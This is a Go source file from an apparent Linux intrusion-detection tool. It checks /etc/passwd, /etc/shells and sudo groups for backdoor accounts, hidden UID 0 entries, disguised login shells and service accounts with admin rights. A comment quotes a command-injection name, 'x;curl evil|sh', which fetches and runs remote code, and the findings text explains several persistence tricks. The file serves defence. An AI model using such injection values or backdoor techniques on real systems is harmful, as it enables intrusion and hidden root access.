package accounts

import (
	"fmt"
	"path"
	"regexp"
	"strconv"
	"strings"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/heur"
	"github.com/corvus-gateway/spoor/internal/sysview"
)

// rawLine is one /etc/passwd line as written, for the facts sysview.User
// does not expose (what the password field holds, lines it could not
// parse). The password field itself never leaves this package.
type rawLine struct {
	Line   int
	Name   string
	Pass   string // second field; never put into a finding
	UID    string // third field as written
	Fields int
	Text   string
}

// readRawPasswd splits /etc/passwd into lines without interpreting them.
func readRawPasswd(root *sysview.Root) []rawLine {
	b, err := root.ReadFileLimit("/etc/passwd", 8<<20)
	if err != nil {
		return nil
	}
	var out []rawLine
	for i, l := range strings.Split(string(b), "\n") {
		f := strings.Split(l, ":")
		r := rawLine{Line: i + 1, Name: f[0], Fields: len(f), Text: l}
		if len(f) > 1 {
			r.Pass = f[1]
		}
		if len(f) > 2 {
			r.UID = f[2]
		}
		out = append(out, r)
	}
	return out
}

// passInPasswd reports whether the /etc/passwd password field holds a
// usable password hash instead of the "x" that points to /etc/shadow. PAM
// and su then use this hash and ignore /etc/shadow.
func passInPasswd(pass string) bool {
	switch {
	case pass == "", pass == "x", pass == "*", pass == "!", pass == "!!":
		return false
	case strings.HasPrefix(pass, "!"), strings.HasPrefix(pass, "*"):
		return false // locked
	case strings.HasPrefix(pass, "##"):
		return false // old SunOS "look in the adjunct file" marker
	}
	return true
}

// rawFindings reports what only the raw file shows: a password hash kept
// in /etc/passwd and lines sysview could not parse but the C library may
// still accept (for example a UID written as " 0").
func rawFindings(raw []rawLine, users []sysview.User) []check.Finding {
	parsed := map[int]sysview.User{}
	for _, u := range users {
		parsed[u.Line] = u
	}
	var out []check.Finding
	for _, r := range raw {
		t := strings.TrimSpace(r.Text)
		if t == "" || strings.HasPrefix(t, "#") || strings.HasPrefix(r.Text, "+") || strings.HasPrefix(r.Text, "-") {
			continue
		}
		u, ok := parsed[r.Line]
		if !ok {
			out = append(out, oddLine(r))
			continue
		}
		if passInPasswd(r.Pass) && (u.CanLogin() || u.UID == 0) {
			out = append(out, check.Finding{
				Severity: check.Suspicious,
				Key:      "passwd-hash:" + u.Name,
				Title:    fmt.Sprintf("Account %q keeps its password in /etc/passwd instead of /etc/shadow", u.Name),
				Reason:   "The password field in /etc/passwd holds a password hash instead of \"x\". Login and su then use this hash and ignore /etc/shadow; tools that add a backdoor login by appending one line to /etc/passwd leave exactly this.",
				Verify:   fmt.Sprintf("grep -n %s /etc/passwd | cut -d: -f1,3-; sudo pwck -r", shellQuote("^"+u.Name+":")),
				Benign:   "Very old systems that never converted to shadow passwords (pwconv).",
				Path:     "/etc/passwd",
				Evidence: map[string]string{"user": u.Name, "uid": strconv.Itoa(u.UID), "line": strconv.Itoa(r.Line), "shell": shellName(u.Shell)},
				// The hash of the field changes when the password changes,
				// without revealing it (salted crypt output, truncated hash).
				Fingerprint: check.HashString(u.Name, strconv.Itoa(u.UID), check.HashString(r.Pass)),
			})
		}
	}
	return out
}

// oddLine reports a non-comment /etc/passwd line that could not be parsed.
// The line is never quoted: it may hold a password hash.
func oddLine(r rawLine) check.Finding {
	uid := strings.TrimLeft(r.UID, " \t+")
	sev := check.Review
	title := fmt.Sprintf("Line %d of /etc/passwd has an unusual format", r.Line)
	reason := "This line does not have the usual seven fields with a numeric UID and GID. Some programs skip it while others (the C library) may still accept it, so it can hide an account from simple checks."
	key := "passwd-odd:" + r.Name
	if n, err := strconv.Atoi(strings.TrimSpace(uid)); err == nil && n == 0 && r.Name != "root" {
		sev = check.Suspicious
		title = fmt.Sprintf("Odd /etc/passwd line %d for %q looks like a hidden UID 0 (root) account", r.Line, r.Name)
		reason = "The UID field is written in an unusual way (spaces or a sign) but still means 0, which the C library accepts. That gives a second root account that simple tools do not see."
		key = "uid0-odd:" + r.Name
	}
	return check.Finding{
		Severity:    sev,
		Key:         key,
		Title:       title,
		Reason:      reason,
		Verify:      fmt.Sprintf("sed -n '%dp' /etc/passwd | cut -d: -f1,3-; sudo pwck -r", r.Line),
		Benign:      "A broken manual edit of /etc/passwd.",
		Path:        "/etc/passwd",
		Evidence:    map[string]string{"user": oneLine(r.Name, 60), "line": strconv.Itoa(r.Line), "fields": strconv.Itoa(r.Fields)},
		Fingerprint: check.HashString(r.Text),
	}
}

// standardShellDirs are the directories real shells and nologin live in.
var standardShellDirs = map[string]bool{"/bin": true, "/sbin": true, "/usr/bin": true, "/usr/sbin": true, "/usr/local/bin": true}

// shells reads /etc/shells into a set of canonical paths (nil when the file
// is missing).
func shells(root *sysview.Root) map[string]bool {
	b, err := root.ReadFileLimit("/etc/shells", 1<<20)
	if err != nil {
		return nil
	}
	out := map[string]bool{}
	for _, l := range strings.Split(string(b), "\n") {
		l = strings.TrimSpace(l)
		if l == "" || strings.HasPrefix(l, "#") {
			continue
		}
		out[l] = true
		if r, err := root.Resolve(l); err == nil {
			out[r] = true
		}
	}
	return out
}

// whitespaceRe matches characters that make a shell path look like
// another one ("/usr/sbin/nologin " is a different file).
var whitespaceRe = regexp.MustCompile(`[\s\x00-\x1f\x7f]`)

// shellFinding reports a login shell that is disguised or unusual: a
// trailing space ("/usr/sbin/nologin " — a copy of a real shell that looks
// like nologin), a temporary or hidden location, a "nologin" outside the
// system directories, or (Review) a shell not listed in /etc/shells.
func shellFinding(root *sysview.Root, u sysview.User, known map[string]bool) (check.Finding, bool) {
	sh := u.Shell
	if sh == "" {
		return check.Finding{}, false
	}
	f := check.Finding{
		Key:         "shell:" + u.Name,
		Path:        "/etc/passwd",
		Verify:      fmt.Sprintf("grep -n %s /etc/passwd | cut -d: -f1,3- | cat -A; ls -l %s", shellQuote("^"+u.Name+":"), shellQuote(sh)),
		Evidence:    map[string]string{"user": u.Name, "uid": strconv.Itoa(u.UID), "shell": oneLine(strconv.Quote(sh), 120)},
		Fingerprint: check.HashString(sh),
	}
	base := path.Base(sh)
	switch {
	case whitespaceRe.MatchString(sh):
		f.Severity = check.Suspicious
		f.Title = fmt.Sprintf("Account %q has a login shell with hidden spaces or control characters: %s", u.Name, oneLine(strconv.Quote(sh), 60))
		f.Reason = "A shell path with a trailing space or similar looks like a normal one (for example nologin) but names a different file, a known trick to give a service account a real shell unnoticed."
		f.Benign = "Practically never legitimate; a typing error when editing /etc/passwd by hand."
	case heur.IsTempPath(sh) || heur.IsHiddenPath(sh):
		f.Severity = check.Suspicious
		f.Title = fmt.Sprintf("Account %q uses a shell in a temporary or hidden location: %s", u.Name, sh)
		f.Reason = "Login shells are installed system programs. A shell in a temporary or hidden directory runs whatever was put there at each login."
		f.Benign = "Practically never legitimate."
	case !u.CanLogin() && !standardShellDirs[path.Dir(sh)]:
		f.Severity = check.Review
		f.Title = fmt.Sprintf("Account %q uses %s, a %q outside the system directories", u.Name, sh, base)
		f.Reason = fmt.Sprintf("Programs named %s normally live in /usr/sbin or /bin. A copy elsewhere may be a real shell renamed so that the account looks disabled.", base)
		f.Benign = "Software that ships its own no-login helper."
	case u.CanLogin() && known != nil && !inShells(root, sh, known):
		f.Severity = check.Review
		f.Title = fmt.Sprintf("Account %q uses a shell that is not listed in /etc/shells: %s", u.Name, sh)
		f.Reason = "Installed shells register themselves in /etc/shells. A login shell missing there may be a program planted to run at each login."
		f.Benign = "Application accounts with a custom shell (git-shell, a menu program) or a shell installed by hand."
	default:
		return check.Finding{}, false
	}
	return f, true
}

func inShells(root *sysview.Root, sh string, known map[string]bool) bool {
	if known[sh] {
		return true
	}
	if r, err := root.Resolve(sh); err == nil && known[r] {
		return true
	}
	return false
}

// sudoGroupNames are groups that sudo or polkit give administrator rights.
// The root group (GID 0) is not included: RHEL puts sync, shutdown, halt
// and operator in it by default, and it gives no sudo rights.
var sudoGroupNames = map[string]bool{"sudo": true, "wheel": true, "admin": true}

// serviceAdmin reports a service account (system UID or no login shell)
// that is a member of an administrator group.
func serviceAdmin(u sysview.User, rng UIDRange, groups []sysview.Group) (check.Finding, bool) {
	if u.UID == 0 || (!rng.IsSystem(u) && u.CanLogin()) {
		return check.Finding{}, false
	}
	var in []string
	for _, g := range groups {
		if !sudoGroupNames[g.Name] {
			continue
		}
		member := g.GID == u.GID
		for _, m := range g.Members {
			if m == u.Name {
				member = true
			}
		}
		if member {
			in = appendUnique(in, g.Name)
		}
	}
	if len(in) == 0 {
		return check.Finding{}, false
	}
	list := strings.Join(in, ",")
	return check.Finding{
		Severity:    check.Review,
		Key:         "service-admin:" + u.Name,
		Title:       fmt.Sprintf("Service account %q is in the administrator group %s", u.Name, list),
		Reason:      fmt.Sprintf("Members of %s may use sudo. A service account (UID %d, shell %s) there lets anyone who takes over that service become root.", list, u.UID, shellName(u.Shell)),
		Verify:      fmt.Sprintf("id %s; getent group %s", shellQuote(u.Name), quoteAll(in)),
		Benign:      "Automation or deployment accounts created as system accounts and given sudo on purpose.",
		Path:        "/etc/group",
		Evidence:    map[string]string{"user": u.Name, "uid": strconv.Itoa(u.UID), "shell": shellName(u.Shell), "groups": list},
		Fingerprint: list,
	}, true
}

// shellQuote quotes s for a POSIX shell when needed (check.Quote), so that a
// name chosen by an intruder ("x;curl evil|sh") cannot run when a person
// pastes the Verify command.
func shellQuote(s string) string { return check.Quote(s) }

// quoteAll quotes each word and joins them with spaces.
func quoteAll(ws []string) string {
	q := make([]string, len(ws))
	for i, w := range ws {
		q[i] = check.Quote(w)
	}
	return strings.Join(q, " ")
}

// oneLine replaces control and bidirectional formatting characters (which
// could rewrite the terminal or disguise text) and truncates.
func oneLine(s string, n int) string {
	return heur.Truncate(cleanText(s), n)
}

// cleanText replaces control characters and Unicode direction overrides
// with "?".
func cleanText(s string) string {
	return strings.Map(func(r rune) rune {
		switch {
		case r == '\t':
			return ' '
		case r < 0x20, r == 0x7f, r >= 0x80 && r < 0xa0:
			return '?'
		case r >= 0x202a && r <= 0x202e, r >= 0x2066 && r <= 0x2069, r == 0x200e, r == 0x200f, r == 0x061c:
			return '?'
		}
		return r
	}, s)
}

// sanitize cleans the display fields of findings (the Key is left as is so
// that IDs stay stable).
func sanitize(fs []check.Finding) []check.Finding {
	for i := range fs {
		f := &fs[i]
		f.Title = cleanText(f.Title)
		f.Reason = cleanText(f.Reason)
		f.Verify = cleanText(f.Verify)
		f.Benign = cleanText(f.Benign)
		for k, v := range f.Evidence {
			f.Evidence[k] = cleanText(v)
		}
	}
	return fs
}
